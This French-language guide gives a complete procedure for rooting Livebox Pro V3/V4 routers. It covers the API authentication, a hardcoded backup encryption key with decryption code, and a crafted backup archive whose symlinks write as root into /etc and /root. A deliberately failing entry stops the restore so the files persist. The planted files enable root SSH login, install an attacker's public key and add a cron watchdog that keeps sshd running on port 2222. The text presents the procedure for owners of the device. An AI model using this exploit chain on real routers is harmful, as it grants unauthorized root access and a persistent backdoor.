# Procédure complète

> **Testé uniquement sur Livebox Pro V3 (firmware SG91170048) et Livebox Pro
> V4 (firmware SG91160118).** Aucun test sur les autres modèles ou firmwares.
> Utilisez cette procédure uniquement sur un appareil qui vous appartient.

## 1. Vue d'ensemble

La Livebox expose une API JSON d'administration sur :

```text
POST http://<IP>/cgi/json-req
```

Cette API permet de télécharger une sauvegarde de configuration, puis de la
restaurer avec la méthode `restoreFrom`.

La sauvegarde utilise un conteneur `AEAD 10` (AES-128-CTR + MAC tronqué). Le
contenu déchiffré est un `gzip` qui contient un `tar`. Le serveur de
restauration extrait ce `tar` en tant que root dans
`/tmp/www/download/filestozip`.

L'extracteur suit les liens symboliques. En plaçant un lien
`customer/dlink_etc -> /etc` dans l'archive, puis des fichiers sous
`customer/dlink_etc/...`, on écrit en root dans `/etc`. Le même principe
fonctionne pour `/root` avec `customer/dlink_root -> /root`.

Enfin, une entrée volontairement invalide (`customer/bad -> /no_such_dir_zz`
suivie de `customer/bad/x`) provoque l'échec de la restauration avec
`XMO_INTERNAL_ERR`, après que les fichiers ont déjà été écrits. Comme la
restauration n'aboutit pas, l'overlay `filesystem2` n'est pas réinitialisé.

## 2. Prérequis

- PC sur le LAN de la box.
- IP LAN de la box.
- Mot de passe de l'interface web admin, utilisateur `admin`.
- Python 3.8 ou plus récent.
- `pycryptodome` : `pip install pycryptodome`.
- Une clé publique SSH, de préférence RSA.

Vérifier l'accès à la box :

```bash
ping <IP>
curl -I http://<IP>/
```

L'interface web répond généralement avec un titre `Livebox`. L'API
`/cgi/json-req` répond aussi sur le port 80.

## 3. Authentification de l'API

Le corps de la requête est un formulaire `application/x-www-form-urlencoded`
avec un unique champ `req` contenant le JSON.

Le client calcule :

```text
md5pass  = md5(password)
ha1      = md5("admin:" + nonce + ":" + md5pass)
auth-key = md5(ha1 + ":" + request_id + ":" + cnonce + ":JSON:/cgi/json-req")
```

Au premier `logIn`, `nonce` est vide et `session-id` vaut `"0"`. Le serveur
renvoie un identifiant de session et un nonce dans les callbacks de la réponse.

Paramètres importants du `logIn` :

- `user` : `admin` ;
- `password` : mot de passe de l'interface web ;
- `persistent` : `"true"` ;
- `session-options.nss` : `[{"name":"ft","uri":"http://orange.fr/data"}]` ;
- `context-flags.get-content-name` : `true` ;
- `context-flags.local-time` : `true` ;
- `capability-depth` : `2`.

Le champ `request.id` doit être identique à l'identifiant utilisé dans
`auth-key`. Après chaque requête, incrémenter l'identifiant.

Codes rencontrés :

| Code | Signification |
|---|---|
| `16777216` | `Ok` |
| `16777238` | `Applied` / `XMO_NO_ERR` |
| `16777223` | `Authentication failure` |
| `16777219` | `Invalid user session` |
| `16777265` | `XMO_INTERNAL_ERR` |

## 4. Téléchargement de la sauvegarde

La méthode `getDownloadURI` sur `Device/DeviceInfo/VendorConfigFile` avec un
nom de fichier vide renvoie une URI de téléchargement :

```json
{
  "id": 0,
  "method": "getDownloadURI",
  "xpath": "Device/DeviceInfo/VendorConfigFile",
  "parameters": {"FileName": ""}
}
```

Réponse observée :

```text
/download/<token>/<id>/device.cfg
```

Le fichier est ensuite récupéré en HTTP GET sur la box. Le token peut être à
usage unique selon le firmware : télécharger immédiatement.

Le script fait automatiquement cette étape avant de fabriquer la sauvegarde
root.

## 5. Format de sauvegarde AEAD 10

| Offset | Taille | Contenu |
|---|---|---|
| `0x00` | 8 | magie ASCII `AEAD 10\0` |
| `0x08` | 4 | taille totale du fichier, uint32 big-endian |
| `0x0C` | 4 | taille de l'AD, uint32 big-endian (7) |
| `0x10` | 16 | IV du mode CTR |
| `0x20` | 16 | MAC tronqué |
| `0x30` | adlen | AD ASCII `default` |
| `0x37` | suite | texte chiffré AES-128-CTR |

- Algorithme : AES-128-CTR, compteur initial = IV sur 128 bits.
- Clé 16 octets : `7da25813dd9d7a153e60a028baddb288`.
- MAC : `sha256(header[0:0x20] + KEY + AD + ciphertext)[:16]`.
- Texte clair : `gzip` puis `tar`.

Le script vérifie la magie, la taille et le MAC avant de déchiffrer.

Exemple Python de déchiffrement :

```python
import hashlib, struct
from Crypto.Cipher import AES
from Crypto.Util import Counter

KEY = bytes.fromhex("7da25813dd9d7a153e60a028baddb288")

def decrypt(data):
    assert data[:8] == b"AEAD 10\x00"
    total, adlen = struct.unpack(">II", data[8:16])
    iv = data[16:32]
    mac = data[32:48]
    ad = data[48:48 + adlen]
    ct = data[48 + adlen:]
    want = hashlib.sha256(data[:0x20] + KEY + ad + ct).digest()[:16]
    assert mac == want and total == len(data)
    ctr = Counter.new(128, initial_value=int.from_bytes(iv, "big"))
    return AES.new(KEY, AES.MODE_CTR, counter=ctr).decrypt(ct)
```

## 6. Contenu de l'archive

Une sauvegarde normale contient notamment :

```text
tmp/www/download/filestozip
tmp/www/download/filestozip/customer
tmp/www/download/filestozip/customer/ringback
tmp/www/download/filestozip/customer/ringback/user
tmp/www/download/filestozip/customer/ringback/trunk
tmp/www/download/filestozip/customer/Moh
tmp/www/download/filestozip/customer/IVR
tmp/www/download/filestozip/backup-cfg.xml.user
```

La sauvegarde root ajoute, après ces entrées :

```text
tmp/www/download/filestozip/customer/dlink_etc -> /etc
tmp/www/download/filestozip/customer/dlink_etc/crontabs/root
tmp/www/download/filestozip/customer/dlink_etc/root_watchdog.sh
tmp/www/download/filestozip/customer/dlink_etc/root_backup_marker.txt
tmp/www/download/filestozip/customer/dlink_etc/ssh/sshd_config
tmp/www/download/filestozip/customer/dlink_root -> /root
tmp/www/download/filestozip/customer/dlink_root/.ssh
tmp/www/download/filestozip/customer/dlink_root/.ssh/authorized_keys
tmp/www/download/filestozip/customer/bad -> /no_such_dir_zz
tmp/www/download/filestozip/customer/bad/x
```

L'archive est créée avec le XML de configuration courant téléchargé à l'étape
précédente. Le format tar est USTAR, avec les entrées en `root:root`, puis
compressée en gzip et chiffrée en AEAD 10.

## 7. Application de la sauvegarde

L'upload se fait en `multipart/form-data` sur :

```text
POST http://<IP>/cgi/upload
```

Parties du formulaire :

- `req` : JSON contenant l'action `restoreFrom` :

```json
{
  "id": 0,
  "method": "restoreFrom",
  "xpath": "Device/DeviceInfo/VendorConfigFile",
  "parameters": {"Source": "FILE", "FileName": "backupfile"}
}
```

- `backupfile` : contenu binaire de la sauvegarde root.

Réponse attendue :

```text
XMO_INTERNAL_ERR
```

Le serveur extrait l'archive, écrit les fichiers en root, puis échoue sur
l'entrée d'abandon. L'overlay n'est pas réinitialisé.

Si la réponse est `XMO_NO_ERR`, la restauration a réussi anormalement et
l'overlay peut être réinitialisé au redémarrage. Le script s'arrête dans ce cas
sans redémarrer la box.

## 8. Fichiers déposés sur la box

- `/etc/ssh/sshd_config` : autorise `root` et `supportssh` par clé publique,
  ports 22 et 2222.
- `/root/.ssh/authorized_keys` : clé publique fournie au script, mode 600.
- `/etc/crontabs/root` : `* * * * * /bin/sh /etc/root_watchdog.sh`.
- `/etc/root_watchdog.sh` : si le port 2222 n'écoute pas, crée
  `/var/run/sshd` et `/var/empty`, puis lance
  `/usr/sbin/sshd -D -e -p 2222`.
- `/etc/root_backup_marker.txt` : contient `ROOT_BACKUP_OK`.

Le script ne modifie pas la configuration réseau, les mots de passe de
l'interface web, les volumes signés `operational` et `rescue`, ni le
bootloader.

## 9. Redémarrage et vérification

Redémarrer la box par l'API :

```json
{"id": 0, "method": "reboot", "xpath": "Device", "parameters": {}}
```

ou par l'interface web ou une coupure d'alimentation. Compter 2 à 5 minutes.

Pendant le boot, `crond` démarre et lit `/etc/crontabs/root`. Le watchdog
lance `sshd` sur le port 2222.

Test de connexion :

```bash
ssh -i lb_root_key -p 2222 \
  -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  -o StrictHostKeyChecking=no root@<IP>
```

Puis :

```bash
id
cat /etc/root_backup_marker.txt
cat /etc/crontabs/root
ps | grep -E 'sshd|crond'
```

Vérifier aussi la persistance avec un second redémarrage.

## 10. Options du script

```text
python scripts/livebox_root.py HOST --password PASSWORD --pubkey FILE
       [--outdir DIR] [--apply] [--reboot] [--ssh-port 2222] [--timeout 420]
```

- Sans `--apply` : télécharge la sauvegarde, fabrique et vérifie la sauvegarde
  root localement, sans rien écrire sur la box.
- `--apply` : envoie la sauvegarde root.
- `--reboot` : redémarre la box via l'API et attend le port SSH.
- `--outdir` : dossier de sortie pour `backup.bin`, `backup.tar`,
  `backup-cfg.xml` et `root_backup.bin`.
- `--pubkey` : clé publique à autoriser pour root.
- `--password` : mot de passe de l'interface web admin.

## 11. Sauvegarde et retour en arrière

Avant toute modification, conservez localement :

- `backup.bin` téléchargé par le script (sauvegarde de configuration
  d'origine) ;
- `backup-cfg.xml` en clair ;
- `root_backup.bin` généré.

Une restauration de configuration réussie (`XMO_NO_ERR`) réinitialise
l'overlay et supprime les fichiers root ajoutés. Il faut alors réappliquer la
sauvegarde root si on veut garder l'accès.

Pour retirer le root depuis un shell root :

```sh
rm -f /etc/crontabs/root /etc/root_watchdog.sh /etc/root_backup_marker.txt
killall sshd 2>/dev/null
cp /opt/squashfs/etc/ssh/sshd_config /etc/ssh/sshd_config
rm -f /root/.ssh/authorized_keys
```

Attention : ne pas supprimer le lien `/etc/rc.d/S99sshd` sans comprendre son
impact. Sur les firmwares testés, le watchdog suffit à lancer `sshd` sur le
port 2222.

## 12. Limites connues

- Testé uniquement sur Livebox Pro V3 (SG91170048) et Livebox Pro V4
  (SG91160118).
- Les autres Livebox, Livebox grand public et firmwares plus récents n'ont pas
  été testés.
- Le mot de passe admin peut avoir été modifié ou réinitialisé : le script
  utilise le mot de passe fourni par l'utilisateur.
- Les très vieux `sshd` peuvent nécessiter une clé RSA et les options
  `HostKeyAlgorithms=+ssh-rsa` et `PubkeyAcceptedAlgorithms=+ssh-rsa`.
- Le port 22 n'est pas toujours accessible ou lancé selon l'état de l'init.
  Le port 2222 est le port fiable.
- Ne pas toucher au bootloader sans sauvegarde complète et sans procédure de
  récupération matérielle.
